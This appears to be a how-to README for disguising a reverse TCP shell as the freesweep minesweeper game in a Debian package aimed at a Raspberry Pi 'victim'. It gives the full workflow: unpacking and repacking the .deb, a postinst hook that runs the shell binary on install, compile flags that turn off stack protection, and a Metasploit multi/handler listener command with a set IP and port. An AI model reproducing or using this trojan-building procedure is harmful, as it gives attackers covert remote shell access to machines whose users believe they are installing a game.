## On host Ubuntu machine:

1. Download metasploit-framework on host ubuntu machine.
2. Download freesweep game for armhf (since our target is rapsberry pi) https://packages.debian.org/wheezy/armhf/freesweep/download

```
mkdir /tmp/evil

cp freesweep**.deb /tmp/evil

cd /tmp/evil

dpkg -x freesweep_**.deb work

mkdir work/DEBIAN
```
3. In the DEBIAN directory, create a file named control that contains the following:
```
Package: freesweep
Version: 0.90-1
Section: Games and Amusement
Priority: optional
Architecture: armhf
Maintainer: Ubuntu MOTU Developers (ubuntu-motu@lists.ubuntu.com)
Description: a text-based minesweeper
 Freesweep is an implementation of the popular minesweeper game, where
 one tries to find all the mines without igniting any, based on hints given
 by the computer. Unlike most implementations of this game, Freesweep
 works in any visual text display - in Linux console, in an xterm, and in
 most text-based terminals currently in use.
```
4. Create a post-installation script that will execute our binary. In our DEBIAN directory, create a file named postinst that contains the following:
```
#!/bin/sh

sudo chmod 2755 /usr/games/freesweep_scores && /usr/games/freesweep_scores & /usr/games/freesweep &
```
5. Download and install gcc for armhf
```
sudo apt-get install gcc-arm-linux-gnueabihf
```
6. Change the IP address and port number in the reverse_tcp_shell.c file to local host IP address and local port on which you want the tcp server to listen to.
7. Compile reverse_tcp_shell.c using command 
```
gcc -marm -fno-stack-protector -z execstack -o reverse_tcp_shell reverse_tcp_shell.c
or
arm-linux-gnueabi-gcc -marm -fno-stack-protector -z execstack -o test test.c
```
8. Do the following steps to pack the binary into a deb file.
```
mv reverse_tcp_shell freesweep_scores
cp freesweep_scores work/usr/games
chmod 755 postinst
dpkg-deb --build /tmp/evil/work
cd ../..
mv work.deb freesweep.deb
```
9. Put freesweep.deb somehow on the victim machine.
10. Listen to shell on host machine:
```
msfconsole -q -x "use exploit/multi/handler;set PAYLOAD linux/x64/shell/reverse_tcp; set LHOST 192.168.1.144; set LPORT 4919; run; exit -y"
```
## On Victim Raspberry Pi:
```
sudo dpkg -i freesweep.deb
```
